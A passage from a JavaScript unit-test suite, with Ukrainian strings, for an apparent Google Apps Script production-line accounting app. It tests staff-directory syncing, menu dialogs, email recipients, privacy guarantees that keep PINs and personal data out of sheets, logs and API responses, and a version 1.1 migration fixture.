    assert.match(r.message, /Персонал із довідника: активних — 11, з PIN — 9, можуть працювати на лініях — 10, можуть відкривати «Керівництво» — 2\./);
    assert.doesNotMatch(r.message, /Підключити довідник персоналу/, 'довідник уже підключено — кроку немає');
    assert.equal(r.roles_copied, 0);
    assert.deepEqual(r.generated, []);
    assert.equal(P.I.ui.alerts.at(-1).title, 'Початкове налаштування');
    assert.equal(P.I.ui.alerts.at(-1).prompt, r.message);
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin');
    const ST = P.sheet('staff');
    assert.match(ST.noteAt(1, ST.col('ID')), /Персонал підключено до довідника/);
    assert.match(ST.noteAt(1, ST.col('PIN (хеш)')), /ключований хеш PIN/);
    // у ручному режимі setup пропонує підключити довідник
    assert.match(J(ready().G.setup()).message, /Якщо людей, ролі та PIN веде окрема таблиця-довідник підприємства — «Облік ліній → Підключити довідник персоналу»/);
    // довідник недоступний
    P.ref.setAccess(false);
    r = J(P.G.setup());
    assert.equal(r.ok, true);
    assert.equal(r.staff_sync.ok, false);
    assert.match(r.staff_sync.message, /немає доступу/);
    assert.match(r.message, /Увага: персонал із довідника не оновлено\. Не вдалося відкрити довідник персоналу/);
    assert.match(setting(P, 'staff_sync_note'), /^Не оновлено /);
    assert.equal(P.rows('staff').length, 11);
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin');
    // зіпсований довідник
    P.ref.setAccess(true);
    P.ref.renameSheet('_REF_Positions', 'Посади');
    r = J(P.G.setup());
    assert.equal(r.staff_sync.ok, false);
    assert.match(r.message, /немає аркуша «_REF_Positions»/);
    assert.equal(P.I.lock.held(), false);
    assertNoSecrets(P, JSON.stringify(P.I.ui.alerts) + P.I.logs.map((l) => l.text).join('\n'), 'вікна й журнал setup', [...REF_PINS, '8642']);
  });

  test('меню «Підключити довідник персоналу»: запит адреси → читання → збереження → підсумок; «Скасувати», не адреса, помилка довідника — нічого не змінюють', () => {
    const P = ready({ ui: true });
    configure(P);
    const ui = P.I.ui, before = staffCells(P);
    const last = () => ui.alerts.at(-1);
    ui.alerts.length = 0;
    // «Скасувати» і закрите вікно
    ui.reply(REF.url, 'CANCEL');
    let r = J(P.G.connectStaffRef());
    assert.deepEqual(r, { ok: false, cancelled: true });
    assert.deepEqual(J(P.G.connectStaffRef()), { ok: false, cancelled: true }, 'вікно закрито без відповіді');
    assert.equal(ui.alerts.length, 0);
    assert.equal(ui.prompts.at(-1).title, 'Підключити довідник персоналу');
    assert.equal(ui.prompts.at(-1).buttons, 'OK_CANCEL');
    assert.match(ui.prompts.at(-1).prompt, /право перегляду довідника/);
    // не адреса
    ui.reply('десь на Диску');
    r = J(P.G.connectStaffRef());
    assert.equal(r.ok, false);
    assert.equal(last().title, 'Довідник персоналу');
    assert.match(last().prompt, /Це не схоже на адресу Google-таблиці/);
    assert.equal(P.I.calls.openById, undefined);
    // таблиці немає / немає доступу / немає аркуша / немає стовпця → вікно з причиною, нічого не збережено
    ui.reply(REF.url);
    r = J(P.G.connectStaffRef());
    assert.equal(r.ok, false);
    assert.match(last().prompt, /^Довідник не підключено\. Не вдалося відкрити довідник персоналу: таблицю не знайдено або до неї немає доступу/);
    const book = addRef(P);
    book.renameSheet('_REF_Positions', 'Посади');
    ui.reply(REF.url);
    assert.match(J(P.G.connectStaffRef()).message, /^Довідник не підключено\. У довіднику персоналу немає аркуша «_REF_Positions»/);
    book.renameSheet('Посади', '_REF_Positions');
    const full = refDemoSheets();
    book.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i === 0 ? row : row.filter((_, c) => c !== 4))));
    ui.reply(REF.url);
    r = J(P.G.connectStaffRef());
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(last().prompt, /^Довідник не підключено\. Довідник, аркуш «_REF_Employees»: немає стовпця «статус»/);
    assert.equal(setting(P, 'staff_source'), '');
    assert.equal(setting(P, 'staff_sync_note'), undefined, 'невдала спроба підключення нічого не записує');
    assert.equal(staffCells(P), before);
    assert.equal(P.ok(P.call('bootstrap')).settings.staff_ref, false);
    // вдале підключення (адреса з пробілами; у довіднику — сім зауважень: показуємо перші пʼять)
    const people = REF.people.map((x) => ({ ...x }));
    for (const id of ['E-101', 'E-102', 'E-104', 'E-105', 'E-106', 'E-107', 'E-109']) people.find((x) => x.id === id).pin = '77x' + id.slice(-2);
    const v = refDemoSheets(people);
    book.setSheet('_REF_Employees', v._REF_Employees);
    ui.reply('  ' + REF.url + '  ');
    r = J(P.G.connectStaffRef());
    assert.equal(r.ok, true, r.message);
    assert.deepEqual(r.staff_sync, { ok: true, total: 12, active: 11, added: 11, updated: 0, deactivated: 0, with_pin: 2, can_use: 10, can_admin: 2, issues: 7 });
    assert.equal('log' in r, false);
    assert.equal(last().title, 'Довідник персоналу');
    assert.equal(last().prompt, r.message);
    assert.match(r.message, /^Довідник персоналу підключено\.\nАктивних працівників: 11 \(рядків у довіднику: 12\)\.\nЗ PIN: 2\.\nМожуть працювати на планшетах ліній: 10\.\nМожуть відкривати «Керівництво» \(власним PIN\): 2\.\nДодано: 11, змінено: 0, вимкнено: 0\./);
    assert.match(r.message, /Зауваження до довідника \(7\):/);
    assert.equal(r.message.split('\n').filter((x) => /^• /.test(x)).length, 5, 'перші пʼять зауважень');
    assert.match(r.message, /\n• Демченко Олена Тестівна: PIN має бути з 4–8 цифр/);
    assert.match(r.message, /… і ще 2\. Повний перелік — у застосунку: «Керівництво → Персонал»\./);
    assert.match(r.message, /Далі персонал оновлюється сам щогодини; одразу — «Облік ліній → Оновити персонал з довідника»\.$/);
    assert.doesNotMatch(r.message, /77x/, 'значення PIN у вікно не потрапляє');
    assert.equal(setting(P, 'staff_source'), REF.url);
    assert.equal(P.rows('staff').length, 1 + 11);
    assert.match(P.sheet('staff').noteAt(1, 1), /Персонал підключено до довідника/);
    // лист «Безпека входу»: довідник підключили з меню таблиці
    const refMail = P.I.mails.filter((x) => x.subject === 'Довідник персоналу підключено');
    assert.equal(refMail.length, 1, JSON.stringify(P.I.mails.map((x) => x.subject)));
    assert.ok(refMail[0].body.includes('меню таблиці (власник або редактор таблиці)') && refMail[0].body.includes(REF.url));
    assert.equal(P.rows('notices').filter((x) => /^staffref:/.test(x['Ключ'])).length, 1);
    assert.equal(P.ok(P.call('bootstrap')).settings.staff_ref, true);
    assert.equal(P.I.lock.held(), false);
    // «Оновити персонал з довідника»
    book.setSheet('_REF_Employees', full._REF_Employees);
    r = J(P.G.syncStaffNow());
    assert.equal(r.ok, true);
    assert.deepEqual(r.staff_sync, { ok: true, total: 12, active: 11, added: 0, updated: 0, deactivated: 0, with_pin: 9, can_use: 10, can_admin: 2, issues: 0 });
    assert.equal(last().title, 'Персонал із довідника');
    assert.match(last().prompt, /^Персонал оновлено з довідника\.\nАктивних працівників: 11 \(рядків у довіднику: 12\)\.\nЗ PIN: 9\./);
    assert.doesNotMatch(last().prompt, /Зауваження/);
    assert.equal(P.ok(adminLogin(P, 'E-105', '1122')).admin, true);
    // ніхто не має потрібних ролей → попередження у вікні
    P.ok(P.admin('settings_save', { values: { roles_use: 'nobody.use', roles_admin: 'nobody.admin' } }));
    r = J(P.G.syncStaffNow());
    assert.match(r.message, /Увага: ніхто не має ролі для роботи на лініях — перевірте параметр «roles_use»\./);
    assert.match(r.message, /Увага: ніхто не має ролі для «Керівництва» — перевірте параметр «roles_admin» \(доти діє лише аварійний PIN\)\./);
    P.ok(P.admin('settings_save', { values: { roles_use: 'line.use mech.use mech.admin shift.master', roles_admin: 'line.admin mech.admin admin' } }));
    // помилка довідника → вікно з причиною; зайняте блокування → зрозумілий текст
    book.setAccess(false);
    r = J(P.G.syncStaffNow());
    assert.equal(r.ok, false);
    assert.match(last().prompt, /^Персонал не оновлено\. Не вдалося відкрити довідник персоналу/);
    book.setAccess(true);
    P.I.lock.hold();
    r = J(P.G.syncStaffNow());
    assert.equal(r.error, 'LOCKED');
    assert.match(last().prompt, /^Персонал не оновлено\. Сервер зайнятий/);
    ui.reply(REF.url);
    assert.equal(J(P.G.connectStaffRef()).error, 'LOCKED');
    P.I.lock.release();
    // вікна не містять ні PIN, ні «чутливих» значень довідника
    assertNoSecrets(P, JSON.stringify(ui.alerts) + JSON.stringify(ui.prompts), 'вікна меню');
    // «Показати токен і PIN»: керівники входять особисто, показаний PIN — аварійний ключ власника; секрет підпису не показано
    const s = J(P.G.showSecrets());
    assert.match(s.message, /Керівники входять у розділ «Керівництво» особисто: обирають себе зі списку й вводять власний PIN/);
    assert.match(s.message, /«PIN керівника», показаний тут, — аварійний ключ власника таблиці/);
    assert.ok(s.message.includes(P.pin) && s.message.includes(P.token));
    assert.ok(!JSON.stringify(s).includes(P.I.properties().AUTH_SECRET));
    assert.deepEqual(Object.keys(s).sort(), ['message', 'ok', 'pin', 'token', 'url']);
  });

  test('меню без вікна (редактор, тригер): адреса — аргументом; у журнал виконання — лише числа, без імен; до setup — підказка', () => {
    const N = project();
    assert.match(J(N.G.connectStaffRef(REF.url)).message, /Спершу виконайте «Облік ліній → Початкове налаштування»/);
    assert.match(J(N.G.syncStaffNow()).message, /Довідник персоналу не підключено\. Скористайтеся «Облік ліній → Підключити довідник персоналу»/);
    const P = ready();
    assert.match(J(P.G.connectStaffRef()).message, /Запустіть з меню таблиці «Облік ліній → Підключити довідник персоналу»/);
    assert.match(J(P.G.connectStaffRef({})).message, /Запустіть з меню таблиці/, 'подія меню замість адреси');
    assert.match(J(P.G.syncStaffNow()).message, /Довідник персоналу не підключено/);
    const people = REF.people.map((x) => ({ ...x }));
    people[0].pin = 'abc';
    P.ref = addRef(P, { people });
    const logsAt = P.I.logs.length;
    let r = J(P.G.connectStaffRef(REF.id));
    assert.equal(r.ok, true);
    assert.equal(r.staff_sync.issues, 1);
    assert.match(r.message, /• Демченко Олена Тестівна: PIN має бути/, 'у результаті (для вікна) — перелік зауважень');
    r = J(P.G.syncStaffNow());
    assert.equal(r.ok, true);
    const logText = P.I.logs.slice(logsAt).map((l) => l.text).join('\n');
    assert.match(logText, /Довідник персоналу: Довідник персоналу підключено\. Оновлено 25\.09\.2026 09:00\. Активних працівників: 11, з PIN: 8\. Додано: 11, змінено: 0, вимкнено: 0\. Зауважень: 1\./);
    assert.match(logText, /Персонал із довідника: Оновлено 25\.09\.2026 09:00\. Активних працівників: 11, з PIN: 8\. Змін немає\. Зауважень: 1\./);
    assert.ok(!REF.people.some((x) => logText.includes(x.name) || logText.includes(x.short_name) || logText.includes(x.id)), 'у журналі — без імен та ID людей');
    assertNoSecrets(P, logText, 'журнал меню');
    assert.equal(setting(P, 'staff_source'), REF.id);
  });

  test('отримувачі листів у режимі довідника: manager_emails і люди з ролями roles_notify; підказки називають довідник', () => {
    const P = refReady({ ui: true });
    const digestTo = () => {
      const st = P.store(), app = P.G.LinesCore.createApp(st, P.G.gasEnv_());
      const to = J(P.G.digestTo_(app));
      assert.deepEqual(to, J(app.buildDigest()).to, 'digestTo_ = app.recipients(\'digest\') = buildDigest().to');
      assert.deepEqual(to, J(app.recipients('digest')));
      return to;
    };
    assert.deepEqual(digestTo().sort(), ['master.demo@example.com', 'mechanic.demo@example.com']);
    assert.doesNotMatch(J(P.G.setup()).message, /manager_emails/, 'отримувачі є — setup не нагадує');
    let r = J(P.G.sendDigestNow());
    assert.equal(r.ok, true, r.message);
    assert.deepEqual(r.to.slice().sort(), ['master.demo@example.com', 'mechanic.demo@example.com']);
    // roles_notify змінили → лише головний механік; плюс manager_emails
    P.ok(P.admin('settings_save', { values: { roles_notify: 'mech.admin', manager_emails: 'boss@example.com' } }));
    assert.deepEqual(digestTo().sort(), ['boss@example.com', 'mechanic.demo@example.com']);
    // нікого: підказка називає обидва місця — «manager_emails» і email у довіднику
    P.ok(P.admin('settings_save', { values: { roles_notify: 'nobody.notify', manager_emails: '' } }));
    assert.deepEqual(digestTo(), []);
    const where = /«manager_emails» на аркуші «Налаштування» або email у довіднику персоналу людям, чия роль чи посада є в параметрі «roles_notify»/;
    r = J(P.G.sendDigestNow());
    assert.equal(r.ok, false);
    assert.match(r.message, where);
    const s = J(P.G.setup());
    assert.match(s.message, /параметр «manager_emails»: адреси керівників через кому \(або email у довіднику персоналу людям, чия роль чи посада є в «roles_notify»\)/);
    assert.doesNotMatch(s.message, /з посадою «Керівник» на аркуші «Персонал»/);
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    P.save('rules', { id: 'R2', line_id: 'L1', title: 'Змащення', interval_days: 7, last_done_date: P.iso(-10 * DAY) });
    const h = J(P.G.hourlyJob());
    assert.equal(h.sent, 0);
    assert.match(h.errors[0], where);
  });
});

/* ================================================================== v1.2: приватність */

describe('ПРИВАТНІСТЬ: з довідника в таблицю застосунку й до клієнтів потрапляє лише дозволене', () => {
  /* таблиця після «звичайного життя»: записи операторів і керівника, синхронізації, збій довідника, задачі, меню */
  function lived() {
    const P = refReady();
    P.save('lines', { id: 'L1', name: 'Лінія фасування №1', kind: 'Фасувальна' });
    P.save('items', { id: 'I1', line_id: 'L1', occasions: 'start', section: 'Огляд', text: 'Огородження справні', type: 'check', critical: true });
    P.save('meters', { id: 'M1', line_id: 'L1', name: 'Вироблено, шт', unit_label: 'шт', mode: 'inc', ask_on_end: true });
    P.save('rules', { id: 'R1', line_id: 'L1', title: 'ТО-1 фасувального автомата', work_type: 'to', interval_days: 30 });
    P.save('rules', { id: 'R2', line_id: 'L1', title: 'Змащення ланцюга', interval_days: 7, last_done_date: P.iso(-10 * DAY) });   // прострочено → лист і запис у «Сповіщення»
    P.ok(P.admin('save', { table: 'staff', row: { id: 'E-101', line_ids: 'L1' } }));
    const op = P.ok(login(P, 'E-101', '0427'));
    const mgr = P.ok(adminLogin(P, 'E-105', '1122'));
    const out = { op, mgr };
    out.checklist = P.ok(as(P, op.token, 'checklist', { id: 'c1', ts: P.iso(), line_id: 'L1', occasion: 'start', operator: 'Демченко О. Т.', staff_id: 'E-101',
      answers: [{ item_id: 'I1', value: 'ok' }], then_event: { id: 'e1', state: 'run' } }, 'Планшет лінії 1'));
    P.advance(HOUR);
    out.event = P.ok(as(P, op.token, 'event', { id: 'e2', ts: P.iso(), line_id: 'L1', state: 'stop', reason: 'Очікування', operator: 'Демченко О. Т.', staff_id: 'E-101' }, 'Планшет лінії 1'));
    out.work = P.ok(as(P, mgr.token, 'work', { id: 'w1', ts: P.iso(), line_id: 'L1', rule_id: 'R1', work_type: 'to', title: 'ТО-1 виконано',
      performer: 'Пробний С. М.', performer_id: 'E-107', staff_id: 'E-105', duration_min: 30 }));
    out.reading = P.ok(as(P, op.token, 'reading', { id: 'r1', ts: P.iso(), meter_id: 'M1', value: 1500, operator: 'Демченко О. Т.', staff_id: 'E-101' }, 'Планшет лінії 1'));
    out.void = P.ok(as(P, mgr.token, 'void', { table: 'events', id: 'e2', note: 'Помилковий запис' }));
    // невдалі входи (PIN — вірні PIN інших людей і просто невірні)
    out.badPin = login(P, 'E-101', '1122', 'Планшет 2');
    login(P, 'E-102', '0427', 'Планшет 2');
    login(P, 'E-104', '4545', 'Планшет 2');
    // синхронізації: зміни, зауваження, збій
    editRef(P, { 'E-103': { pin: '0427' }, 'E-106': { pin: '33x44' } });        // у двох людей однаковий PIN; у одного — зіпсований
    out.sync = P.ok(as(P, mgr.token, 'staff_sync'));
    P.ref.setAccess(false);
    out.syncFail = P.admin('staff_sync');
    J(P.G.hourlyJob());
    P.ref.setAccess(true);
    P.advance(HOUR);
    out.hourly = J(P.G.hourlyJob());
    out.daily = J(P.G.dailyJob());
    out.setup = J(P.G.setup());
    out.menuSync = J(P.G.syncStaffNow());
    out.plan = J(P.G.refreshPlan());
    out.settings = P.ok(as(P, mgr.token, 'settings_save', { values: { company: 'ТОВ «Приватність»', manager_emails: 'boss@example.com' } }));
    out.clear = P.ok(P.admin('settings_save', { values: { staff_source: '' } }));
    out.connect = P.ok(P.admin('settings_save', { values: { staff_source: REF.url, staff_ref_employees: ' _REF_Employees ' } }));
    assert.equal(out.connect.staff_sync.active, 11);
    return { P, out };
  }

  test('кожна клітинка таблиці застосунку: жодного PIN, телефону, дати народження, пароля; хеші PIN — лише в стовпці «PIN (хеш)» аркуша «Персонал»', () => {
    const { P } = lived();
    const pins = [...REF_PINS, '33x44'];
    const { cells, hashes } = assertCellsClean(P, pins);
    assert.ok(cells > 250, 'перевірено клітинок: ' + cells);
    assert.ok(P.I.sheetNames().length >= TABLES.length);
    assert.equal(P.rows('events').length, 2);
    assert.equal(P.rows('works').length, 1);
    assert.ok(P.rows('notices').length >= 1);
    // хеші: у кожного свій (ключ — секрет, людина й PIN): однаковий PIN двох людей не видно; це не «голий» sha256 від PIN
    assert.equal(hashes.length, 9, '9 активних людей із PIN (у E-103 тепер PIN, у E-106 — зіпсований)');
    assert.equal(new Set(hashes).size, 9);
    assert.notEqual(P.row('staff', 'E-103')['PIN (хеш)'], P.row('staff', 'E-101')['PIN (хеш)'], 'той самий PIN 0427 — різні хеші');
    for (const pin of REF_PINS) {
      assert.ok(!hashes.includes(LinesCore.sha256(pin)), 'sha256(PIN)');
      assert.ok(!hashes.includes(LinesCore.hmac(pin, pin)), 'hmac без секрету');
    }
    // в іншої таблиці (інший секрет) хеш того самого PIN тієї самої людини — інший
    const Q = refReady();
    assert.notEqual(Q.row('staff', 'E-101')['PIN (хеш)'], P.row('staff', 'E-101')['PIN (хеш)']);
    // стовпець «PIN» рядків із довідника порожній; звільненого зі списку немає взагалі (ні email, ні імені)
    assert.ok(P.rows('staff').every((x) => x.PIN === ''));
    const all = P.I.sheetNames().map((n) => JSON.stringify(P.I.sheet(n).values())).join('\n');
    assert.ok(!all.includes('former.demo@example.com') && !all.includes('Колишній'), 'звільненого, якого не було в «Персонал», не скопійовано');
    // з довідника взято лише дозволені стовпці: заголовків «Телефон», «Дата народження», «Пароль» у таблиці застосунку немає
    assert.ok(!/Телефон|Дата народження|Пароль/.test(P.sheet('staff').header().join('|')));
    assert.deepEqual(P.sheet('staff').header(), SCHEMA.staff.cols.map((c) => c.t));
    // властивості скрипту й кеш: лише відомі ключі; жодного PIN чи значення з довідника (секрет і токен — випадкові рядки)
    const props = P.I.properties();
    assert.deepEqual(Object.keys(props).sort(), ['ADMIN_PIN', 'API_TOKEN', 'AUTH_SECRET', 'DAILY_TRIGGER', 'LAST_DAILY']);
    assert.ok(!REF.sentinel.test(JSON.stringify(props)));
    for (const pin of pins) assert.ok(!Object.values(props).includes(pin), 'PIN у властивостях скрипту');
    for (const k of P.I.cache.keys()) {
      assert.match(k, /^fl_(lg|ls|adm|lk|ref)_([0-9a-f]{32}|all|long|n)$/, 'ключ кешу — без ID людини й пристрою');
      const v = P.I.cache.get(k);
      if (v !== null) assert.match(v, CACHE_VALUE_RE, 'у кеші — лічильник і ключовані відбитки, не PIN');
    }
    // журнал виконання й листи
    const logText = P.I.logs.map((l) => l.text).join('\n');
    assertNoSecrets(P, logText, 'журнал виконання', pins);
    assert.ok(!REF.people.some((x) => logText.includes(x.name) || logText.includes(x.short_name)), 'імен із довідника в журналі виконання немає');
    assert.ok(P.I.mails.length >= 1);
    assertNoSecrets(P, JSON.stringify(P.I.mails), 'листи', pins);
    // довідник сервер тільки читає
    const emp = P.ref.sheet(REF.sheets.employees).values();
    assert.equal(emp.length, 14);
    assert.ok(emp.slice(2).every((row) => REF.sentinel.test(row.join('|'))), 'рядки довідника з «чутливими» значеннями на місці');
    assert.ok(!Object.keys(P.I.calls).some((k) => /^(setValues?|appendRow|clear\w*|insert\w*|delete\w*):_REF_/.test(k)), 'жодного запису в аркуші довідника');
    assert.ok(P.I.calls['getValues:_REF_Employees'] >= 5 && P.I.calls['getValues:_REF_Positions'] >= 5);
  });

  test('відповіді API (планшет, керівник, аварійний PIN) і результати задач: без pin, pin_hash, PIN і «чутливих» значень довідника', () => {
    const { P, out } = lived();
    const pins = [...REF_PINS, '33x44'];
    const op = out.op.token, mgr = out.mgr.token;
    const res = { ...out };
    for (const [who, call] of [['планшет', (a, p) => P.call(a, p)], ['оператор', (a, p) => as(P, op, a, p)], ['керівник', (a, p) => as(P, mgr, a, p)], ['аварійний PIN', (a, p) => P.admin(a, p)]]) {
      res[who + ': bootstrap'] = P.ok(call('bootstrap', {}));
      res[who + ': ping'] = P.ok(call('ping', {}));
      res[who + ': line'] = P.ok(call('line', { line_id: 'L1', days: 3 }));
      res[who + ': check_detail'] = P.ok(call('check_detail', { id: 'c1' }));
      res[who + ': history'] = P.ok(call('history', {}));
      res[who + ': dashboard'] = P.ok(call('dashboard', {}));
      res[who + ': plan'] = P.ok(call('plan', {}));
      res[who + ': login'] = P.ok(call('login', { staff_id: 'E-109', pin: '7788' }));
      res[who + ': login без PIN'] = P.ok(call('login', { staff_id: 'E-108' }));
      res[who + ': login BAD_PIN'] = call('login', { staff_id: 'E-107', pin: '7788' });
      res[who + ': login NO_ACCESS'] = call('login', { staff_id: 'E-110', pin: '9900' });
      res[who + ': batch'] = P.ok(call('batch', { ops: [{ op_id: 1, action: 'bootstrap' }, { op_id: 2, action: 'save', table: 'staff', row: { id: 'E-102', line_ids: 'L1' } },
        { op_id: 3, action: 'login', staff_id: 'E-101', pin: '0427' }, { op_id: 4, action: 'staff_sync' }] }));
      if (who === 'керівник' || who === 'аварійний PIN') {
        res[who + ': admin_check'] = P.ok(call('admin_check', {}));
        res[who + ': staff_sync'] = P.ok(call('staff_sync', {}));
        res[who + ': save staff'] = P.ok(call('save', { table: 'staff', row: { id: 'E-104', line_ids: 'L1', pin: '0000', pin_hash: 'x' } }));
        res[who + ': settings_save'] = P.ok(call('settings_save', { values: { warn_days: 6 } }));
        res[who + ': digest_preview'] = P.ok(call('digest_preview', {}));
        res[who + ': notices'] = P.ok(call('notices', {}));
        res[who + ': recompute'] = P.ok(call('recompute', {}));
        res[who + ': remove staff'] = call('remove', { table: 'staff', id: 'E-104' });
      } else {
        assert.equal(call('staff_sync', {}).error, 'ADMIN_REQUIRED', who);
      }
    }
    assert.ok(Object.keys(res).length > 60);
    for (const [what, r] of Object.entries(res)) {
      const d = assertClean(P, r, what, pins);
      assert.ok(d.vals.length > 0, what);
    }
    // те, що планшету про людей видно: ім'я, посада, підрозділ, роль, ознаки — і все
    const pub = res['планшет: bootstrap'].staff[0];
    assert.deepEqual(Object.keys(pub).sort(), ['active', 'can_admin', 'can_use', 'department', 'has_pin', 'id', 'line_ids', 'name', 'position', 'role', 'short_name', 'sort']);
    assert.equal('email' in pub || 'roles' in pub || 'source' in pub, false);
    assert.equal(res['керівник: bootstrap'].staff.find((s) => s.id === 'E-105').email, 'master.demo@example.com', 'керівник бачить email (дозволений стовпець)');
    assert.equal(res['планшет: bootstrap'].admin, false);
    assert.equal(res['оператор: bootstrap'].admin, false);
    assert.equal(res['керівник: bootstrap'].admin, true);
    for (const who of ['планшет', 'оператор']) {
      const s = res[who + ': bootstrap'].settings;
      for (const k of ['staff_source', 'staff_ref_employees', 'staff_ref_positions', 'roles_use', 'roles_admin', 'roles_notify', 'staff_sync_note', 'manager_emails']) assert.equal(k in s, false, who + ': ' + k);
      assert.equal(s.staff_ref, true);
    }
    // помилка синхронізації: лише код і текст
    assert.deepEqual(Object.keys(out.syncFail).sort(), ['error', 'message', 'ok']);
    // підсумок синхронізації: числа, зауваження без значення PIN
    assert.deepEqual(Object.keys(out.sync).sort(), ['active', 'added', 'can_admin', 'can_use', 'deactivated', 'issues', 'issues_total', 'note', 'ok', 'synced_at', 'total', 'updated', 'with_pin']);
    assert.deepEqual(out.sync.issues.map((x) => Object.keys(x).sort()), [['emp_id', 'name', 'problem', 'text']]);
    assert.ok(!JSON.stringify(out.sync).includes('33x44'));
    // службові адреси сервера розробника теж не віддають секрет підпису у відповідях /exec (див. тест dev-server)
  });

  test('ручний режим: PIN з аркуша «Персонал» теж не потрапляє ні у відповіді, ні в журнал', () => {
    const P = ready();
    configure(P);
    P.save('staff', { id: 'S1', pin: '0427' });
    P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', pin: '13572468', email: 'master@example.com' });
    const pins = ['0427', '13572468'];
    const mgr = P.ok(login(P, 'S2', '13572468'));
    const res = [P.ok(P.call('bootstrap')), P.ok(P.admin('bootstrap')), P.ok(as(P, mgr.token, 'bootstrap')), mgr, P.ok(login(P, 'S1', '0427')), login(P, 'S1', '13572468'),
      P.ok(P.admin('save', { table: 'staff', row: { id: 'S1', pin: '0427', name: 'Олена Коваленко' } })), P.ok(P.admin('history', {})), P.ok(P.admin('dashboard', {})),
      J(P.G.hourlyJob()), J(P.G.setup())];
    res.forEach((r, i) => {
      const d = deep(r);
      for (const k of ['pin', 'pin_hash', '_ref', 'secret']) assert.ok(!d.keys.has(k), 'відповідь ' + i + ': ключ ' + k);
      for (const v of d.vals) for (const pin of pins) assert.ok(v.trim() !== pin && !(isProse(v) && pinInText(v, pin)), 'відповідь ' + i + ': PIN');
    });
    const logText = P.I.logs.map((l) => l.text).join('\n');
    for (const pin of pins) assert.ok(!pinInText(logText, pin), 'PIN у журналі');
    assert.equal(P.row('staff', 'S1').PIN, '0427', 'у ручному режимі PIN лежить на аркуші «Персонал» — як і раніше');
    assert.equal(P.row('staff', 'S1')['PIN (хеш)'], '');
  });
});

/* ================================================================== v1.2: оновлення з версії 1.1 */

/* заголовки аркушів версії 1.1, що змінилися у 1.2 (решта аркушів — ті самі), і параметри «Налаштувань» 1.1 */
const V11_HEAD = {
  staff: ['ID', 'ПІБ', 'Посада', 'Лінії', 'Email', 'PIN', 'Порядок', 'Активний'],
  events: ['ID', 'Час', 'ID лінії', 'Стан', 'Причина', 'Продукт / формат', 'Оператор', 'ID працівника', 'Примітка', 'Повʼязаний запис', 'Попередній стан',
    'Мотогодини лінії', 'Запусків', 'Позначка', 'Пристрій', 'Записано', 'Анульовано', 'Причина анулювання'],
  checks: ['ID', 'Завершено', 'Розпочато', 'ID лінії', 'Коли', 'Оператор', 'ID працівника', 'Продукт / формат', 'Результат', 'Пунктів', 'Зауважень', 'Поза нормою',
    'Не заповнено', 'Н/З', 'Коментар', 'Пристрій', 'Записано', 'Анульовано', 'Причина анулювання'],
  works: ['ID', 'Завершено', 'Розпочато', 'ID лінії', 'ID агрегату', 'Вид', 'ID регламенту', 'Що зроблено', 'Опис', 'Причина / несправність', 'Замінені деталі',
    'Параметри налаштування', 'Продукт / формат', 'Виконавець', 'ID працівника', 'Тривалість, хв', 'Простій, хв', 'Мотогодини лінії', 'Лічильник', 'Статус', 'Пристрій',
    'Записано', 'Анульовано', 'Причина анулювання'],
  readings: ['ID', 'Час', 'ID лічильника', 'ID лінії', 'ID агрегату', 'Значення', 'Тип обліку', 'Оператор', 'ID події', 'Примітка', 'Лічильник скинуто / замінено',
    'Пристрій', 'Записано', 'Анульовано', 'Причина анулювання']
};
const V11_SETTINGS = ['company', 'tz', 'manager_emails', 'digest_hour', 'digest_mode', 'instant_due', 'instant_checklist', 'instant_repair', 'warn_days', 'warn_pct',
  'checklist_valid_hours', 'require_start_checklist', 'require_end_checklist', 'avg_window_days', 'plan_horizon_days', 'long_run_hours', 'refresh_sec', 'stop_reasons',
  'products', 'app_url', 'sheet_url'];
/* нові у 1.2 і 1.3 стовпці — у тому порядку, в якому setup дописує їх праворуч (порядок схеми) */
const V12_ADDED = {
  staff: ['ПІБ коротко', 'Підрозділ', 'ID посади', 'Роль в обліку', 'Ролі доступу', 'PIN (хеш)', 'Джерело', 'Оновлено з довідника'],
  events: ['Хто вказав причину', 'Причину підтверджено', 'Підтвердження особи', 'Хто анулював'],
  checks: ['Підтвердження особи', 'Хто анулював'],
  works: ['ID виконавця', 'Підтвердження особи', 'Хто анулював'],
  readings: ['ID працівника', 'Підтвердження особи', 'Хто анулював']
};

/* Таблиця, якою її лишила версія 1.1. Дані створює сервер (звичайні запити), після чого аркуші, що змінилися у 1.2,
   перебудовуються у вигляд 1.1: лише стовпці 1.1 у порядку 1.1, роль людини — під заголовком «Посада» з випадним
   списком ролей, PIN — «Звичайний текст», сітка — під ширину схеми 1.1; з «Налаштувань» прибрано параметри 1.2,
   із властивостей скрипту — AUTH_SECRET */
function v11Project() {
  const P = ready();
  configure(P);
  P.ok(P.admin('settings_save', { values: { company: 'ТОВ «Стара версія»', manager_emails: 'boss@example.com', warn_days: 5 } }));
  P.save('staff', { id: 'S1', pin: '0427' });
  P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', email: 'master@example.com', pin: '13579' });
  P.save('staff', { id: 'S3', name: 'Віктор Мельник', role: 'mechanic', line_ids: 'L1' });
  P.save('staff', { id: 'S4', name: 'Петро Колишній', role: 'setter', active: false });
  P.save('staff', { id: 'S5', name: 'Степан Бригадир', role: 'operator', line_ids: 'L1', pin: '2468' });
  P.ok(P.call('checklist', { id: 'c1', ts: P.iso(), started: P.iso(-10 * MIN), line_id: 'L1', occasion: 'start', operator: 'Олена Коваленко', staff_id: 'S1',
    product: 'Кетчуп 300 г', answers: START_OK, then_event: { id: 'e1', state: 'run' } }));
  P.advance(2 * HOUR);
  P.ok(P.call('event', { id: 'e2', ts: P.iso(), line_id: 'L1', state: 'stop', reason: 'Очікування', operator: 'Олена Коваленко', staff_id: 'S1' }));
  P.advance(20 * MIN);
  P.ok(P.call('event', { id: 'e3', ts: P.iso(), line_id: 'L1', state: 'run', operator: 'Олена Коваленко', staff_id: 'S1' }));
  P.advance(HOUR);
  P.ok(P.call('work', { id: 'w1', ts: P.iso(), line_id: 'L1', rule_id: 'R1', work_type: 'to', title: 'ТО-1 виконано', performer: 'Віктор Мельник', staff_id: 'S3', duration_min: 30 }));
  P.ok(P.call('reading', { id: 'r1', ts: P.iso(), meter_id: 'M1', value: 700, operator: 'Олена Коваленко' }));
  P.ok(P.admin('void', { table: 'events', id: 'e2', note: 'Помилковий запис' }));
